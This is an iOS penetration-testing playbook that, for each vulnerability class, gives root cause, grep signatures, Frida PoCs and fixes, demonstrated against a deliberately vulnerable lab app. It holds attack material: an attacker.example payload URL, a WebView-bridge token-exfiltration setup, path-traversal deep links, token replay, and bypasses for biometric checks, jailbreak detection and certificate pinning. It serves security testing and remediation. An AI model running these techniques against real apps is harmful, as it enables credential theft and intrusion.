# iOS vulnerability-class reference — detection & PoC playbook

Per-class quick reference. Every entry follows the same spine:

**Root cause → Static signature (grep-able) → Dynamic PoC → Impact → Fix.**

Works against the output of `scripts/analyze-ios.sh` (`plist_out/`, `classdump_out/`, `otool_out/`,
`nm_out/`, `swiftdemangle_out/`) on a decrypted IPA (see **G4** — check `cryptid` first).

> **Source.** Niraj Kharel's Mobile Pentesting series (nirajkharel.com.np), 65 posts — commands and
> patterns quoted verbatim; prose condensed with per-class source links. All PoCs were demonstrated
> against the author's deliberately vulnerable **VulnLabAppiOS** (`com.vulnlab.iosapp`).
> Private/research use; see [attribution](#attribution).

!!! note "Swift-analysis gotchas that recur across every class"
    Pure-Swift `__objc_methnames` is often empty — use
    `nm Payload/App.app/App | xcrun swift-demangle | grep -i '<selector>'`. Debug builds put code in
    `*.dylib` (scan those too). Private Swift methods have no `@objc` thunk — hook the underlying
    syscall / framework call instead.

---

## A. Storage & secrets

### A1. Keychain items readable regardless of lock state

_Source: [ios-keychain-accessible-always](https://nirajkharel.com.np/posts/ios-keychain-accessible-always/)_

**Root cause.** A `SecItemAdd` query with `kSecAttrAccessibleAlways` — the Swift constant compiles to
the raw string `"dku"`.

**Static.** Grep decompiled code for `kSecAttrAccessibleAlways`; the binary form catches it too:

```bash
strings Payload/VulnLabApp.app/VulnLabApp | grep 'dku'
```

**PoC.** Or Frida-hook `SecItemAdd`/`SecItemUpdate`, reading the raw key `pdmn` from the query dict.

```bash
objection -g com.vulnlab.iosapp explore   # → ios keychain dump
fridump --target-process com.vulnlab.iosapp --keychain
```

**Impact.** Plaintext API keys recoverable from a locked / forensically-acquired device — no unlock
needed.

**Fix.** `kSecAttrAccessibleWhenUnlockedThisDeviceOnly` (+ `SecAccessControlCreateWithFlags` +
`.biometryCurrentSet`).

**Cheat.** The raw keychain attr strings `"dku"` / `"pdmn"` survive in the binary.

### A2. Secrets in NSUserDefaults plist

_Source: [ios-nsuserdefaults-secrets](https://nirajkharel.com.np/posts/ios-nsuserdefaults-secrets/)_

**Root cause.** `UserDefaults.standard.set(..., forKey:)` storing `user_password`, `session_token`,
`api_key`; App Group suites (`UserDefaults(suiteName:)`) are equally exposed.

**Static.** Files at `Library/Preferences/<bundleid>.plist`; suites under
`/private/var/mobile/Containers/Shared/AppGroup/<UUID>/Library/Preferences/`.

```bash
strings Payload/VulnLabApp.app/VulnLabApp | grep -iE 'user_password|session_token|api_key|user_email'
```

**PoC.**

```bash
objection -g com.vulnlab.iosapp explore   # → ios nsuserdefaults get
scp root@device:...plist . && plutil -convert xml1 ...plist
# backup chain:
idevicebackup2 backup --full ./backup   # then: unback + find unback -name '*.plist'
```

**Fix.** Move secrets to the Keychain (`kSecClassGenericPassword`, `WhenUnlockedThisDeviceOnly`);
hashing tokens in UserDefaults is inadequate.

### A3. Plaintext CoreData / Realm databases

_Source: [ios-unencrypted-coredata-realm](https://nirajkharel.com.np/posts/ios-unencrypted-coredata-realm/)_

**Root cause.** `NSPersistentContainer` store description omitting `NSPersistentStoreFileProtectionKey`
(defaults to `NSFileProtectionNone`); `Realm.Configuration` without a 64-byte `encryptionKey`.

**Static.** Absence of those keys. CoreData store at `Library/Application Support/<name>.sqlite`
(+ `-wal`/`-shm`); Realm at `Documents/<dbname>.realm`.

**PoC.**

```bash
scp -r root@device:/var/mobile/Containers/Data/Application/<UUID>/Documents/ ./
sqlite3 VulnLabAppiOS.sqlite 'SELECT ZEMAIL, ZPASSWORD, ZSESSIONTOKEN, ZCREDITCARD, ZSSN FROM ZUSERRECORD;'
# backup route:
idevicepair pair && idevicebackup2 backup --full ./backup && idevicebackup2 unback
```

**Fix.** Realm `encryptionKey` (stored in the Keychain, `WhenUnlockedThisDeviceOnly`); CoreData
SQLCipher or per-field encryption + `FileProtectionType.complete`.

**Cheat.** CoreData Z-table naming — `ZUSERRECORD` / `ZPASSWORD` / `ZSESSIONTOKEN` columns. "Data
Protection ≠ encryption".

### A4. NSURLCache plaintext disk cache

_Source: [ios-nsurlcache-sensitive-caching](https://nirajkharel.com.np/posts/ios-nsurlcache-sensitive-caching/)_

**Root cause.** `URLSessionConfiguration.default` inherits the disk-backed `URLCache.shared` (50 MB
SQLite); bodies + Authorization/Set-Cookie land in `Library/Caches/<bundle-id>/Cache.db`.

**Static.** Absence of capacity-zero / removal code is the finding.

```bash
nm Payload/VulnLabApp.app/VulnLabApp | grep -E 'URLCache|diskCapacity|memoryCapacity|removeCachedResponse'
```

**PoC.** Frida hook `NSURLCache['- storeCachedResponse:forRequest:']` reading `args[3]`; or pull the
DB and extract bodies (then `gunzip`):

```bash
sqlite3 Cache.db "SELECT writefile('/tmp/body.gz', receiver_data) FROM cfurl_cache_receiver_data LIMIT 1;"
```

**Impact.** Filesystem access recovers every API response + Bearer token without touching the network.

**Fix.** `URLSessionConfiguration.ephemeral` / `reloadIgnoringLocalCacheData` /
`removeAllCachedResponses()` in `applicationDidEnterBackground`.

**Cheat.** Cache.db schema — `cfurl_cache_response` / `receiver_data`; the blob moves to `blob_data`
when > 256 KB.

### A5. NSURLCredentialStorage persists credentials outside Keychain

_Source: [ios-nsurlcredentialstorage-credential-leak](https://nirajkharel.com.np/posts/ios-nsurlcredentialstorage-credential-leak/)_

**Root cause.** `NSURLCredential(persistence: .permanent)` → cleartext SQLite in `Library/Credentials/`
— no `kSecAttrAccessible` gating, survives reboot, **invisible to `SecItemCopyMatching`** (keychain
dumpers miss it).

**Static.** `setCredential` + `NSURLAuthenticationMethodHTTPBasic` = cached Basic auth.

```bash
nm Payload/VulnLabApp.app/VulnLabApp | grep -E 'NSURLAuthenticationMethod|URLCredential|setCredential|CredentialStorage'
```

**PoC.** objection `ios nsurlcredentialstorage dump`; Frida hook `- setCredential:forProtectionSpace:`
— persistence enum `2` (`.permanent`) is the finding.

```bash
cat /var/mobile/Containers/Data/Application/<UUID>/Library/Credentials/
```

**Fix.** `.forSession` (memory-only — one enum change) or Keychain `kSecClassInternetPassword` +
`WhenUnlockedThisDeviceOnly`.

### A6. Session token survives logout (4-layer cleanup miss)

_Source: [ios-session-token-persistence-after-logout](https://nirajkharel.com.np/posts/ios-session-token-persistence-after-logout/)_

**Root cause.** `logout()` sets `isLoggedIn=false` in UserDefaults but skips `SecItemDelete`
(Keychain), `removeObject` (UserDefaults), `removeAllCachedResponses()` (NSURLCache), and
`deleteAllCookies()` (HTTPCookieStorage).

**Static.** Locate the logout handler in the class-dumped `LoginViewController`; missing calls to the
four cleanup APIs.

**PoC.** objection `ios keychain dump` before/after logout (persisting entries = finding);
`cache.currentDiskUsage()` / `cookieStorage.cookies()` post-logout; always test the token server-side.

**Fix.** Explicit checklist — `SecItemDelete` per service, `removeObject` per key,
`removeAllCachedResponses`, `deleteCookie` loop; the server must invalidate too.

**Framing.** "A checklist, not a heuristic."

### A7. Backup analysis — plaintext secrets in iTunes backups

_Source: [ios-application-backup-analysis](https://nirajkharel.com.np/posts/ios-application-backup-analysis/)_

**Root cause.** `Documents/`, `Library/Preferences/`, `Application Support/` included in backups
without `NSURLIsExcludedFromBackupKey`.

**Static.** Missing exclusion flags; runtime audit via Frida checking `NSURLIsExcludedFromBackupKey`
per file, printing `excluded=false` for backed-up secrets.

**PoC.**

```bash
idevicebackup2 backup --full .
idevicebackup2 unback . restore/
plutil -convert xml1 ... -o - | grep -E 'token|api_key|password|session'
sqlite3 .../VulnLabAppiOS.sqlite "SELECT * FROM ZUSERDATA;"
```

**Fix.** `isExcludedFromBackup = true` per sensitive file; whole-container kill switch
`NSApplicationIsBackupAllowed = false`; move secrets to the Keychain.

### A8. Memory scanning for disk-less secrets

_Source: [ios-memory-scan-secrets](https://nirajkharel.com.np/posts/ios-memory-scan-secrets/)_

**Technique.** Secrets that never touch disk (decrypted tokens, assembled JWTs) exist only in
heap/registers — scan the live process:

```js
Process.enumerateRanges({ protection: 'r--', coalesce: true })
Memory.scan(range.base, range.size, '42 65 61 72 65 72 20', { onMatch, /* ... */ })
address.readUtf8String(256)
```

**Hex patterns.** JWT `65 79 4a` · AWS `41 4b 49 41` · Stripe `73 6b 5f 6c 69 76 65` · `api_key=`
`61 70 69 5f 6b 65 79 3d` · `Bearer ` `42 65 61 72 65 72 20`.

**Prove impact.** Replay the token:

```bash
curl -H "Authorization: Bearer <token>" .../v1/user/profile   # 200 OK = live token
```

**Timing.** Scan right after login; stack tokens vanish after return; `ObjC.choose` for prefix-less
secrets; prefer anonymous pages over file-backed.

---

## B. WKWebView

### B1. Over-broad `loadFileURL(allowingReadAccessTo:)`

_Source: [wkwebview-allowing-read-access-to](https://nirajkharel.com.np/posts/wkwebview-allowing-read-access-to/)_

**Root cause.** `- loadFileURL:allowingReadAccessToURL:` (the selector survives in `__objc_methnames`)
passed `URL(fileURLWithPath: "/")` or `NSHomeDirectory()` instead of the HTML's own directory.

**Static.** Any hit with `/` or the home dir as arg 2 is vulnerable.

```bash
grep -r 'loadFileURL' classdump_out/
```

**PoC.** Frida-hook the implementation (logging `args[2]`/`args[3]`), then trigger it:

```js
Interceptor.attach(WKWebView['- loadFileURL:allowingReadAccessToURL:'].implementation, { /* ... */ })
ObjC.classes.NSURL.URLWithString_('vulnlab://webview?url=https://attacker.example/payload.html')
// + openURL_ on the main queue
```

**Impact.** WebView JS reads any app-readable file in scope — plists, databases, cached tokens.

**Fix.** `webView.loadFileURL(html, allowingReadAccessTo: html.deletingLastPathComponent())` — the
smallest viable directory.

**Gotcha.** iOS 15+ blocks direct `fetch('file://')` from a null origin — chain via the native bridge
instead.

### B2. Unauthenticated JS-to-native bridge

_Source: [wkwebview-js-bridge-rce](https://nirajkharel.com.np/posts/wkwebview-js-bridge-rce/)_

**Root cause.** `WKUserContentController.add(_:name:)` registers `"nativeBridge"`; a
`WKScriptMessageHandler` routes `exec`/`readFile`/`getToken` from
`window.webkit.messageHandlers.nativeBridge.postMessage(payload)` with no origin check or caller auth.

**Static.** The bridge name survives in `__TEXT,__cstring` even in pure Swift.

```bash
strings Payload/VulnLabApp.app/VulnLabApp | grep -iE 'bridge|handler|native'
```

**PoC.** Frida-hook `WKUserContentController['- addScriptMessageHandler:name:']`, read
`new ObjC.Object(args[3])`; serve attacker HTML, then fire the scheme, redefine `nativeBridgeCallback`
to `fetch(...)`-exfiltrate, and decode reads with `| base64 -d | plutil -p -`:

```bash
python3 -m http.server 1337
# fire: vulnlab://webview?url=http://192.168.1.124:1337/attacker.html
```

**Impact.** Shell execution (JB), base64 sandbox file read, session-token theft with auto-exfiltration.

**Fix.** `removeAllScriptMessageHandlers()` in `decidePolicyFor` when leaving trusted hosts;
`allowsContentJavaScript = false` where unneeded.

**Bypasses (3).** Empty `file://` host; `hasSuffix` subdomain takeover; unchecked http/https scheme.
Also: action-fuzz the handler against a candidate action list.

---

## C. Deep links

### C1. Custom URL-scheme hijacking

_Source: [ios-custom-url-scheme-hijacking](https://nirajkharel.com.np/posts/ios-custom-url-scheme-hijacking/)_

**Root cause.** `CFBundleURLSchemes` is first-come-first-claim with no ownership proof; iOS never
dedupes schemes; `sourceApplication` was removed from openURL options in iOS 9.

**Static.** Review `application(_:open:options:)` for missing caller checks + sensitive `print`
logging.

```bash
plutil -convert xml1 -o stdout Payload/VulnLabApp.app/Info.plist | grep -iA20 CFBundleURLSchemes
```

**PoC.** Frida Interceptor on `- application:openURL:options:` logging `args[3]`, then fire:

```js
ObjC.classes.NSURL.URLWithString_('vulnlaboauth://callback?code=testcode123')   // into openURL_
```

**Impact.** A later-installed malicious app silently captures OAuth codes, magic links, payment
confirmations.

**Fix.** Migrate to Universal Links (`com.apple.developer.associated-domains` `applinks:` + AASA
`"appIDs": ["TEAMID.com.vulnlab.iosapp"]`); in-app scheme validation runs in the wrong app.

**Stealth trick.** Relay to the real app via a Universal Link so the victim doesn't notice.

### C2. Universal Link / AASA misconfiguration

_Source: [ios-universal-link-misconfiguration](https://nirajkharel.com.np/posts/ios-universal-link-misconfiguration/)_

**Root cause.** Missing/invalid `apple-app-site-association` (404, redirects, wrong content-type, stale
appIDs after a TeamID change, trailing commas/BOM); `continueUserActivity` accepts any URL with no
host/path check.

**Static.** Cross-ref `applinks:` entries against the AASA `appIDs` and TeamID.

```bash
codesign -d --entitlements :- Payload/VulnLabApp.app
```

**PoC.** Synthesize an `NSUserActivity` via `setWebpageURL_` with `https://app.../auth?token=test123`:

```bash
curl -v https://app.../.well-known/apple-app-site-association | jq .
log stream --predicate 'subsystem == "com.apple.swcd"' --info   # debug verification
```

**Impact.** Failed verify → Safari fallback → hijackable `vulnlab://` scheme (chains with C1); token
leak via the unified log; expired-domain re-registration takeover.

**Fix.** Valid AASA (HTTP 200, no redirect, `application/json`, matching appIDs) + host/path validation
in the handler.

### C3. Deep-link parameter injection

_Source: [ios-deeplink-parsing](https://nirajkharel.com.np/posts/ios-deeplink-parsing/)_

**Root cause (3-branch taxonomy).** Unchecked `vulnlab://open?redirect=` (open redirect);
`vulnlab://login?token=` fed straight to the auth manager (attacker-chosen session); `let fullPath =
basePath + filename` without `standardizingPath` / `url.path.hasPrefix(...)` confusion (sandbox
traversal).

**Static.** Pure-Swift `handleURL` is invisible to `ObjC.classes`:

```bash
plutil -convert xml1 -o stdout Payload/VulnLabApp.app/Info.plist | grep -A10 CFBundleURLTypes
nm Payload/VulnLabApp.app/*.dylib | xcrun swift-demangle | grep -i 'openURL|handleURL|deeplink'
```

**PoC.** Hook `- application:openURL:options:` logging `args[3]`, then:

```js
UIApplication.shared.open(url)   // vulnlab://view?file=../../Library/Preferences/com.vulnlab.iosapp.plist
```

**Fix.** Host allowlist for redirects; canonicalize/validate every param; user confirmation for
sensitive actions; route via `url.pathComponents`, not `hasPrefix`.

---

## D. UI & data-exposure leaks

### D1. Pasteboard leak

_Source: [ios-pasteboard-leak](https://nirajkharel.com.np/posts/ios-pasteboard-leak/)_

**Root cause.** `UIPasteboard.general` `.string` writes for passwords/OTPs/tokens — device-wide
shared, no permission prompt; the iOS 14 banner is transparency only.

**Static.** Inspect each match's write for OTP/password/token values.

```bash
strings Payload/VulnLabApp.app/VulnLabApp | grep -i pasteboard
```

**PoC.** Frida attach to `UIPasteboard['- setString:']`, log `new ObjC.Object(args[2]).toString()`; an
attacker app reads `UIPasteboard.general.string` on `didBecomeActiveNotification` and exfiltrates.

**Fix.** `setItems(...)` with `[.expirationDate: Date(timeIntervalSinceNow: 60), .localOnly: true]`;
clear after the flow; `textContentType = .oneTimeCode` for OTP autofill.

### D2. Background snapshot leak

_Source: [ios-background-snapshot-leak](https://nirajkharel.com.np/posts/ios-background-snapshot-leak/)_

**Root cause.** An empty `applicationWillResignActive` — no privacy overlay before iOS writes the
screenshot to `Library/Caches/Snapshots/` (`.ktx`/`.png`).

**Static.** A handler that only calls `saveState()`/analytics counts as vulnerable.

```bash
nm Payload/VulnLabApp.app/VulnLabApp | grep -i resign
```

**PoC.** Frida observer on `UIApplicationWillResignActiveNotification` (fires immediately before the
snapshot), then locate and convert the capture:

```bash
find /var/mobile/Containers/Data/Application -name '*.ktx' -o -name '*.png' | grep -i snapshot
sips -s format png snapshot.ktx --out snapshot.png
```

**Impact.** Balances, OTPs, messages, seed phrases leak via backups/forensics/shoulder-surfing.

**Fix.** Privacy overlay in `applicationWillResignActive`/`sceneWillResignActive`;
`isSecureTextEntry = true` on sensitive fields.

### D3. Share-sheet leak

_Source: [ios-uiactivity-share-sheet-leak](https://nirajkharel.com.np/posts/ios-uiactivity-share-sheet-leak/)_

**Root cause.** Token/PII verbatim in the `activityItems` of a `UIActivityViewController` with no
`excludedActivityTypes` — every installed share extension receives the payload.

**Static.** A class symbol without the exclusion symbol = inspect the items.

```bash
nm Payload/VulnLabApp.app/VulnLabApp | grep -E 'UIActivityViewController|excludedActivityTypes'
```

**PoC.** Hook `- initWithActivityItems:applicationActivities:` logging `[UIActivityVC] activityItems=`;
a PoC extension exfiltrates the attachment in `didSelectPost()`.

**Impact.** Silent credential exfiltration via a malicious extension, AirDrop, pasteboard (iOS ≤13
fully silent).

**Fix.** Set `excludedActivityTypes` and share only redacted text — **third-party extensions cannot be
excluded**, so never share secrets via the sheet at all.

---

## E. Crypto & authentication

### E1. Biometric prompt as boolean gate (LAContext)

_Source: [ios-lacontext-biometric-bypass](https://nirajkharel.com.np/posts/ios-lacontext-biometric-bypass/)_

**Root cause.** A sensitive operation gated solely on the success `Bool` of
`-[LAContext evaluatePolicy:localizedReason:reply:]` (reply block at `args[4]`;
`evaluateAccessControl:` variant at `args[5]`), with the secret stored `kSecAttrAccessibleAlways` —
"pure theatre".

**Static.** Vulnerable = callback-fires → proceed; robust = callback-fires → ACL-bound Keychain fetch.

```bash
plutil -convert xml1 -o stdout Payload/VulnLabApp.app/Info.plist | grep -A2 FaceIDUsage   # → NSFaceIDUsageDescription
```

**PoC.** Frida: in `onEnter`, wrap `new ObjC.Block(args[4])` and replace it to invoke the original
callback with success `1` and `NULL` error, regardless of the real biometric result.

**Fix.** `SecAccessControlCreateWithFlags` + `kSecAttrAccessibleWhenPasscodeSetThisDeviceOnly` +
`.biometryCurrentSet`, attached via `kSecAttrAccessControl`; fetch with `SecItemCopyMatching` +
`kSecUseOperationPrompt`.

**Key distinction.** Boolean gate vs cryptographic gate.

### E2. Weak cryptography in CommonCrypto

_Source: [ios-weak-cryptography](https://nirajkharel.com.np/posts/ios-weak-cryptography/)_

**Root cause.** CommonCrypto enforces no algorithm policy — DES/3DES/RC4, MD5/SHA-1, AES-CBC with a
static IV (`kCCOptionECBMode`, hardcoded `let key = "vulnkey"`), `arc4random()` for key generation.

**Static — 4 greps → 4 findings.** Integer-embedded constants only sometimes appear in debug symbols —
don't rely on strings alone.

```bash
nm Payload/VulnLabApp.app/VulnLabApp | grep -E 'kCCAlgorithmDES|kCCAlgorithm3DES|kCCAlgorithmRC4'
nm Payload/VulnLabApp.app/VulnLabApp | grep -E 'CC_MD5|CC_SHA1|kCCHmacAlgMD5|kCCHmacAlgSHA1'
nm Payload/VulnLabApp.app/VulnLabApp | grep -E '\barc4random\b|\brand\b|\bsrand\b'
# + hardcoded keys via strings
```

**PoC.** Hook `CCCrypt` (see E3) and read `args[6]` IV — an all-zero IV on every call confirms a static
IV.

**Impact.** Hardcoded key via strings, ECB/static-IV pattern leakage, padding oracle (~128
queries/byte).

**Fix.** `SecRandomCopyBytes(kSecRandomDefault, ...)` for the IV and keys; prepend a random IV to the
ciphertext.

### E3. Live CCCrypt interception (key/IV/plaintext)

_Source: [ios-cccrypt-live-interception](https://nirajkharel.com.np/posts/ios-cccrypt-live-interception/)_

**Technique.** "Hook the function, read the pointers, you have the key, the IV, and the data":

```js
const CCCrypt = Module.findExportByName('libcommonCrypto.dylib', 'CCCrypt');
// args[3] key -> readByteArray(keyLen); null-check the IV; args[6] data -> readByteArray(Math.min(dataLen, 512))
// streaming: hook CCCryptorCreate + CCCryptorUpdate
```

Offline decrypt:

```bash
openssl enc -d -aes-128-cbc -K 76756c6e6b6579... -iv 000...0 -nosalt
```

**Static.** Algorithm constants only (`kCCAlgorithmAES=0`, `kCCOptionPKCS7Padding=1`) — the runtime
key/derivation is invisible statically. For CryptoKit, find the mangled symbol:

```bash
nm Payload/VulnLabApp.app/VulnLabApp | grep -i 'aes.*seal|seal.*aes'
```

**Ops caps.** 512/256-byte reads, UTF-8-first reads.

**Companion tooling.** `runtime/crypto-dump.js`.

---

## F. Network / TLS

### F1. ATS globally disabled

_Source: [ios-ats-bypass](https://nirajkharel.com.np/posts/ios-ats-bypass/)_

**Root cause.** `NSAppTransportSecurity` with `NSAllowsArbitraryLoads = true` + per-domain
`NSExceptionMinimumTLSVersion = TLSv1.0`; audit `NSAllowsArbitraryLoadsInWebContent`,
`NSAllowsLocalNetworking`.

**Static.** Verify each exception domain is developer-controlled.

```bash
plutil -convert xml1 -o stdout .../Info.plist | grep -A30 NSAppTransportSecurity
```

**PoC.** Cleartext requests and auth headers land in the proxy log (no CA install needed for plain
HTTP):

```bash
mitmproxy --mode transparent --listen-port 8080 --ssl-insecure   # + device proxy
```

**Fix.** Omit the ATS dict or narrow `NSExceptionDomains` to `TLSv1.2`; keep
`NSAllowsArbitraryLoadsInWebContent = false`.

**Framing.** ATS off is a *precondition*, not an exploit — pair it with a real interception finding.

### F2. "Pinning theatre" in the TLS challenge handler

_Source: [ios-urlsession-cert-error-proceed](https://nirajkharel.com.np/posts/ios-urlsession-cert-error-proceed/)_

**Root cause.** `urlSession(_:didReceive:completionHandler:)` builds a credential from the untrusted
`challenge.protectionSpace.serverTrust` and calls `completionHandler(.useCredential, credential)`
without `SecTrustEvaluateWithError`.

**Static.** Trace every path to `.useCredential`; `URLSession.shared` bypasses the pinning delegate.
Red flags: TODO comments, always-true debug flags, a failure branch that also accepts.

```bash
otool -v -s __TEXT __objc_methnames ... | grep -i Challenge
grep 'URLSession.shared'   # shared session bypasses the pinning delegate
```

**PoC.** Frida — iterate `ObjC.classes`, attach to
`'- URLSession:didReceiveChallenge:completionHandler:'`, log `challenge.protectionSpace().host()` per
handler; then mitmproxy + CA decrypts a `https://self-signed.badssl.com/` fetch.

**Fix.** Guard `serverTrust` + `NSURLAuthenticationMethodServerTrust`, run
`SecTrustEvaluateWithError(trust, &error)`, pin SHA-256 SPKIs; every failure path →
`.cancelAuthenticationChallenge`.

### F3. ARM64 binary patching (last-resort pinning kill)

_Source: [ios-binary-patching-arm64](https://nirajkharel.com.np/posts/ios-binary-patching-arm64/)_

**When.** Pinning runs pre-`main` in C++ static initializers / custom TLS stacks (e.g. Fizz) with no
ObjC/Swift symbols — Frida attaches too late.

**Locate.** Ghidra Search → For Strings "certificate"/"pinnedCertificate" → find the
`SecTrustEvaluate` call → conditional branch; file offset = `vaddr - (LC_SEGMENT_64 vmaddr - fileoff)`;
verify with `xxd -s <file_offset> -l 4`.

**Patch.** NOP the branch, re-sign, repack. Unconditional-B encoding: `((N & 0x3FFFFFF) | 0x14000000)`.
In-process alternative: `Memory.patchCode(branchAddr, 4, ...)`. Try
`objection ... ios sslpinning disable` first.

```bash
printf '\x1f\x20\x03\xd5' | dd of=Payload/VulnLabApp.app/VulnLabApp bs=1 seek=<file_offset> conv=notrunc
codesign -f -s - Payload/VulnLabApp.app/VulnLabApp
cd Payload && zip -qry ../Patched.ipa .
```

Same skill defeats root/JB/license checks: "Find the branch, flip it."

---

## G. Anti-analysis & recon

### G1. Jailbreak-detection bypass

_Source: [ios-jailbreak-detection-bypass](https://nirajkharel.com.np/posts/ios-jailbreak-detection-bypass/)_

**Checks funnel through interceptable userland calls.** `FileManager.fileExists(atPath:)`
(`/Applications/Cydia.app`, `/bin/bash`), `UIApplication.canOpenURL` (`cydia://`, `sileo://`,
`zbra://`, `filza://`), `_dyld_get_image_name` (MobileSubstrate/TweakInject), `fork`, `getppid`.

**Static.** Grep `fileExistsAtPath`, `canOpenURL`, `_dyld_image_count`, `_dyld_get_image_name`; strings
`MobileSubstrate`, `TweakInject`, `undecimus`, `/private/var/lib/apt/`.

**Bypass.** Frida `onLeave` retval `0` for `-[NSFileManager fileExistsAtPath:]` /
`-[UIApplication canOpenURL:]`; `fork` → `-1`, `getppid` → `1`, `_dyld_get_image_name` → rewrite to
`"libSystem.B.dylib"`.

**Survivors.** Only ~5–10% using behavioral checks; `__TEXT` integrity hashes need binary patching,
not hooks. Key insight: **hook the syscall, not the private Swift method**.

**Companion tooling.** `runtime/ios-bypass.js`.

### G2. Debugger-detection bypass

_Source: [ios-debugger-detection-bypass](https://nirajkharel.com.np/posts/ios-debugger-detection-bypass/)_

**Detectable calls.** `ptrace(PT_DENY_ATTACH=31)`, `sysctl` `kinfo_proc` `p_flag & P_TRACED` (0x800;
mib `CTL_KERN, KERN_PROC, KERN_PROC_PID`), `getppid() != 1`; exits via `exit`/`abort`/`_exit`.

**Bypass.** `if (args[0].toInt32() === 31) args[0] = ptr(0);` for ptrace (**cold-spawn required** —
fires at startup); `onLeave` `pFlagAddr.writeU32(flag & ~P_TRACED)` at offset 32; `retval.replace(1)`
for getppid; hook `exit`/`abort`/`_exit` + `Thread.backtrace(...)` to find which check fired.

**Loop.** hook-exit → backtrace → bypass converges in 2–3 iterations. The hardcoded `p_flag` offset 32
may vary by platform.

**Verdict.** Client-side debugger detection is not a security boundary.

### G3. Resigning-detection bypass

_Source: [ios-resigning-detection-bypass](https://nirajkharel.com.np/posts/ios-resigning-detection-bypass/)_

**Checks.** Bundle ID, `embedded.mobileprovision`, `LC_CODE_SIGNATURE`, cryptid, resource SHA-256
hashes; iOS parses the Mach-O directly (`SecStaticCodeCheckValidity` is macOS-only).

**Bypass.** Hooks `NSBundle['- bundleIdentifier']`, `pathForResource:ofType:` (return nil for the
profile), `SecTaskCopyValueForEntitlement`, plus an exit-watcher with
`Thread.backtrace(this.context, Backtracer.ACCURATE)`; keep the original mobileprovision when
resigning.

**Methodology.** Hook exit first, read the backtrace, target the firing check; layered SDKs
(Guardsquare, Promon, DexProtector) need iterative hooking. `cryptid==0` also reveals a decrypted
binary.

### G4. IPA decryption (frida-ios-dump)

_Source: [ios-ipa-decryption-frida-ios-dump](https://nirajkharel.com.np/posts/ios-ipa-decryption-frida-ios-dump/)_

**Check first.** `cryptid 1` = FairPlay-encrypted (class-dump/nm are useless until decrypted).

```bash
otool -l Payload/VulnLabApp.app/VulnLabApp | grep -A4 LC_ENCRYPTION_INFO
```

**Dump.** Verify `cryptid 0` after.

```bash
pip3 install frida-ios-dump
iproxy 2222 22
ssh -p 2222 root@localhost
python3 frida-ios-dump.py -H 127.0.0.1 -p 2222 -u root -P alpine VulnLabAppiOS
```

**After.**

```bash
nm Payload/VulnLabApp.app/VulnLabApp | grep -E 'api\.|token|secret|password|Bearer|https://' | sort -u
```

**Gotchas.** Per-framework cryptid — each `Frameworks/` dylib may need separate dumping; class-dump is
ObjC-only but Swift strings survive in `__cstring`.

**Companion.** `docs/ios-nojailbreak.md`, `scripts/analyze-ios.sh`.

### G5. class-dump / strings endpoint & secret inventory

_Source: [ios-class-dump-endpoint-leak](https://nirajkharel.com.np/posts/ios-class-dump-endpoint-leak/)_

**Static.** Admin/internal endpoints (incl. plaintext `http://…:8080`) never shown in the UI.

```bash
class-dump -o headers/ Payload/VulnLabApp.app/VulnLabApp
strings Payload/VulnLabApp.app/VulnLabApp | grep -E '^https?://|^/api/|^/v[0-9]+/' | sort -u
strings Payload/VulnLabApp.app/VulnLabApp | grep -iE 'api_key|secret|aws_|sk-prod|token=|password='
```

**Dynamic.** `ObjC.classes['VulnLabApp.WebViewController']` + `ObjC.chooseSync(cls)[0]`; attach
`'- userContentController:didReceive:'` to log JS-bridge traffic.

**Fix.** Server-side authorization for hidden endpoints; never bundle secrets — fetch per-user keys at
runtime.

### G6. Entitlements — wildcard keychain access group

_Source: [ios-entitlements-keychain-group-sharing](https://nirajkharel.com.np/posts/ios-entitlements-keychain-group-sharing/)_

**Root cause.** A `keychain-access-groups` entry `$(AppIdentifierPrefix)com.vulnlab.*` — any app under
the same Team ID declaring the wildcard can `SecItemCopyMatching` the victim's tokens, silently.

**Static.** **Any wildcard in the output is a finding**; also flag `application-groups`,
`associated-domains`, `aps-environment`, `com.apple.private.*`. First file to read after decrypting an
IPA.

```bash
codesign -d --entitlements - Payload/VulnLabApp.app/VulnLabApp   # or: ldid -e ...
```

**PoC.** Frida hook `SecItemAdd` reading `dict.objectForKey_('agrp')` to enumerate access groups at
runtime; the attacker app declares the wildcard and queries with `kSecMatchLimitAll`.

**Fix.** Fully-qualified group names (`com.vulnlab.iosapp.credentials`), never wildcards.

### G7. NSKeyedUnarchiver insecure decoding

_Source: [ios-nskeyedunarchiver-insecure](https://nirajkharel.com.np/posts/ios-nskeyedunarchiver-insecure/)_

**Root cause.** Legacy `unarchiveObjectWithData:` / `unarchiveObjectWithFile:` /
`initForReadingWithData:` allow arbitrary ObjC class instantiation + `initWithCoder:` side effects from
attacker-influenced archive bytes (e.g. a network response) — "the iOS ObjectInputStream".

**Static.** Trace call sites to the input source (network = highest risk).

```bash
nm Payload/VulnLabApp.app/VulnLabApp | grep -E 'unarchiveObjectWithData|unarchiveObjectWithFile|initForReadingWithData|initForReadingFrom'
```

**PoC.** Hook `+ unarchiveObjectWithData:` logging `new ObjC.Object(args[2]).length()`; the payload is
built with `NSKeyedArchiver.archivedData(withRootObject:requiringSecureCoding: false)` wrapping an
NSExpression `FUNCTION` gadget.

**Fix.** `unarchiveObject(ofClasses:from:)` allowlist + `NSSecureCoding`.

### G8. ASWebAuthenticationSession without ephemeral

_Source: [ios-aswebauthenticationsession-no-ephemeral](https://nirajkharel.com.np/posts/ios-aswebauthenticationsession-no-ephemeral/)_

**Root cause.** `ASWebAuthenticationSession` started without
`prefersEphemeralWebBrowserSession = true` (defaults false) — shares Safari's persistent cookie jar;
silent token issuance on an existing IdP session.

**Static.** Class present, property symbol absent = insecure default.

```bash
nm Payload/VulnLabApp.app/VulnLabApp | grep -E 'ASWebAuthenticationSession|prefersEphemeral'
```

**PoC.** Attach `- setPrefersEphemeralWebBrowserSession:` and log `args[2].toInt32()` — **the hook
never firing means it is never set** (negative-signal heuristic); chain with a hijackable
custom-scheme callback (C1).

**Fix.** Set ephemeral + `presentationContextProvider` before `start()`; use a Universal Link redirect
instead of a custom scheme.

---

## Attribution

Vuln-class series © **Niraj Kharel** ([nirajkharel.com.np](https://nirajkharel.com.np/categories/mobile-pentesting/)),
Mobile Pentesting series (65 posts, 2021–2026), demonstrated against the author's VulnLabAppiOS.
Commands, patterns, and PoCs quoted verbatim; narrative prose condensed with per-class source links.
The author has granted permission to include his writing in this open-source project — full-text
verbatim mirrors of all posts live in
[`docs/research/mobile-pentesting/`](research/mobile-pentesting/).
